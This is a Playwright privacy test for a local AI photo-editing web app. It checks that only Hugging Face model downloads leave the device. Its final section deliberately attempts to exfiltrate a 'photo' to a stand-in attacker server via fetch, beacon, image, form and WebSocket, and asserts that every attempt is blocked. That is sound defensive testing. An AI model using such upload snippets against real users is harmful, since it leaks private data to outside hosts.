// Privacy check against the PRODUCTION build, served the way GitHub Pages serves it (static files, sub-path, no headers).
// Runs the main flows and fails if any request leaves the device except a model download, then proves that
// deliberate upload attempts from the page and from the AI workers are blocked.
// Usage: npm run build && node tests/e2e/privacy.mjs
import { createRequire } from 'node:module';
import { execSync } from 'node:child_process';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
const require = createRequire(import.meta.url);
let chromium;
try { ({ chromium } = require('playwright')); } catch { ({ chromium } = require(path.join(execSync('npm root -g').toString().trim(), 'playwright'))); }

const root = path.resolve(path.dirname(new URL(import.meta.url).pathname), '../..');
const dist = path.join(root, 'dist');
const BASE = '/home/';
const types = { '.html': 'text/html', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css', '.wasm': 'application/wasm', '.svg': 'image/svg+xml', '.webmanifest': 'application/manifest+json' };
const server = http.createServer((req, res) => {
  let p = decodeURIComponent(new URL(req.url, 'http://x').pathname);
  if (!p.startsWith(BASE)) { res.writeHead(404).end(); return; }
  p = path.join(dist, p.slice(BASE.length) || 'index.html');
  if (!p.startsWith(dist) || !fs.existsSync(p) || fs.statSync(p).isDirectory()) p = path.join(dist, 'index.html');
  res.writeHead(200, { 'Content-Type': types[path.extname(p)] ?? 'application/octet-stream' });
  fs.createReadStream(p).pipe(res);
}).listen(5331, '127.0.0.1');
const ORIGIN = 'http://localhost:5331';
// A stand-in for "some other server": if anything ever arrives here, data left the app.
const received = [];
const attacker = http.createServer((req, res) => {
  received.push(`${req.method} ${req.url}`);
  res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*', 'Cross-Origin-Resource-Policy': 'cross-origin' }).end('ok');
}).listen(5332, '127.0.0.1');
const EVIL = 'http://127.0.0.1:5332';

const ALLOWED = [/^huggingface\.co$/, /\.huggingface\.co$/, /\.hf\.co$/];
const proxy = process.env.HTTPS_PROXY || process.env.https_proxy;
const browser = await chromium.launch({ proxy: proxy ? { server: proxy, bypass: 'localhost,127.0.0.1' } : undefined });
const ctx = await browser.newContext({ viewport: { width: 900, height: 780 } });
const page = await ctx.newPage();
const offDevice = [];
const onRequest = (r) => {
  const u = new URL(r.url());
  if (u.origin === ORIGIN || u.protocol === 'blob:' || u.protocol === 'data:') return;
  offDevice.push({ method: r.method(), host: u.host, url: r.url(), postData: !!r.postData() });
};
ctx.on('request', onRequest);
page.on('worker', (w) => w.on?.('request', onRequest));
const violations = [];
await page.exposeFunction('__cspViolation', (v) => violations.push(v));
await page.addInitScript(() => document.addEventListener('securitypolicyviolation', (e) => window.__cspViolation(`${e.violatedDirective} → ${e.blockedURI}`)));

if (process.env.DEBUG) {
  page.on('console', (m) => console.log('   [console]', m.type(), m.text().slice(0, 300)));
  page.on('pageerror', (e) => console.log('   [pageerror]', e.message));
  page.on('requestfailed', (r) => console.log('   [failed]', r.url().slice(0, 120), r.failure()?.errorText));
}
let failed = false;
const check = (name, ok, extra = '') => { console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${extra ? '  ' + extra : ''}`); if (!ok) failed = true; };
const idle = async () => { await page.waitForTimeout(300); await page.waitForSelector('.busy', { state: 'detached', timeout: 240000 }); };
const status = (t) => page.waitForFunction((t) => document.querySelector('.panel-title strong')?.textContent?.includes(t), t, { timeout: 240000 });

try {
  await page.goto(ORIGIN + BASE);
  await page.waitForSelector('.home');
  await page.waitForFunction(() => self.crossOriginIsolated, null, { timeout: 15000 }).catch(() => {});
  await page.waitForSelector('.home');
  check('service worker active and page isolated', await page.evaluate(() => !!navigator.serviceWorker.controller && self.crossOriginIsolated));

  // scene: import, select, lift + move, remove
  await page.setInputFiles('[data-testid=scene-file]', path.join(root, 'tests/fixtures/room1.jpg'));
  await page.waitForSelector('.editor', { timeout: 240000 }); await idle();
  const box = await page.locator('.stage-frame canvas').boundingBox();
  await page.click('button[title=Select]'); await status('Tap an object');
  await page.mouse.click(box.x + box.width * 0.6, box.y + box.height * 0.71); await status('Selected');
  await page.click('button[title^="Lift it out"]'); await idle();
  await page.click('button[title=Select]'); await status('Tap an object');
  await page.mouse.click(box.x + box.width * 0.2, box.y + box.height * 0.8); await status('Selected');
  await page.click('button[title=Remove]'); await idle();
  // store item from a photo
  await page.click('button[title=Back]');
  await page.setInputFiles('[data-testid=item-file]', path.join(root, 'tests/fixtures/room2.jpg'));
  await page.waitForSelector('.pick-box', { timeout: 240000 }); await idle(); await status('Tap the furniture');
  const pb = await page.locator('.pick-box').boundingBox();
  await page.mouse.click(pb.x + pb.width * 0.87, pb.y + pb.height * 0.8); await status('Selected');
  await page.click('button:has-text("Lift it out")'); await idle();
  await page.click('button:has-text("Save to library")'); await page.waitForSelector('.art-card');
  console.log('      flows ran: scene import, depth, selection, lift, remove + inpaint, store item → library');

  const bad = offDevice.filter((r) => !ALLOWED.some((re) => re.test(r.host)) || !['GET', 'HEAD'].includes(r.method) || r.postData);
  check('nothing sent off the device during normal use', bad.length === 0, bad.length ? JSON.stringify(bad.slice(0, 5)) : '');
  const hosts = [...new Set(offDevice.map((r) => r.host))];
  check('only model downloads went out', offDevice.every((r) => /\.(onnx|json|txt)(\?|$)/.test(new URL(r.url).pathname) || r.host.endsWith('hf.co')), `${offDevice.length} GETs to ${hosts.join(', ') || '(none — models cached)'}`);
  check('no policy violations from the app itself', violations.length === 0, violations.slice(0, 3).join(' | '));
  violations.length = 0;

  // Deliberate exfiltration attempts must fail — from the page and from every background worker.
  const attempt = `(async () => {
    const tries = [
      () => fetch('${EVIL}/upload', { method: 'POST', body: 'photo' }),
      () => fetch('${EVIL}/pixel.gif?data=photo'),
      () => fetch('${EVIL}/no-cors', { method: 'POST', body: 'photo', mode: 'no-cors' }),
      // an allowed host, but uploading to it must still be refused
      () => fetch('https://huggingface.co/api/upload', { method: 'POST', body: 'photo' }),
    ];
    const out = [];
    for (const t of tries) { try { await t(); out.push('SENT'); } catch { out.push('blocked'); } }
    return out;
  })()`;
  const pageRes = await page.evaluate(attempt);
  check('page cannot upload or contact other hosts', pageRes.every((r) => r === 'blocked'), JSON.stringify(pageRes));
  await page.evaluate((evil) => {
    navigator.sendBeacon(evil + '/beacon', 'photo');
    new Image().src = evil + '/img.gif?data=photo';
    const f = document.createElement('form'); f.method = 'POST'; f.action = evil + '/form'; f.target = '_blank'; document.body.append(f); f.submit(); f.remove();
    try { new WebSocket(evil.replace('http', 'ws') + '/ws'); } catch { /* blocked */ }
  }, EVIL);
  await page.waitForTimeout(1500);
  const workers = page.workers();
  let tested = 0;
  for (const w of workers) {
    // WebAssembly thread-pool workers sit blocked waiting for work and cannot run a script; they are skipped.
    const r = await Promise.race([w.evaluate(attempt), new Promise((res) => setTimeout(() => res(null), 8000))]);
    const name = path.basename(new URL(w.url()).pathname);
    if (!r) { console.log(`      skipped ${name} (busy thread-pool worker)`); continue; }
    tested++;
    check(`worker ${name} cannot upload`, r.every((x) => x === 'blocked'), JSON.stringify(r));
  }
  check('app workers were tested', tested >= 2, `${tested} of ${workers.length} workers`);
  await page.waitForTimeout(500);
  check('the other server received nothing (fetch, beacon, image, form, websocket)', received.length === 0, received.join(', '));
  check('the browser reported the blocked attempts', violations.length > 0, `${violations.length} policy violations`);
} catch (e) {
  failed = true;
  console.log('FAIL  exception', e.message);
} finally {
  await browser.close();
  server.close();
  attacker.close();
}
process.exit(failed ? 1 : 0);
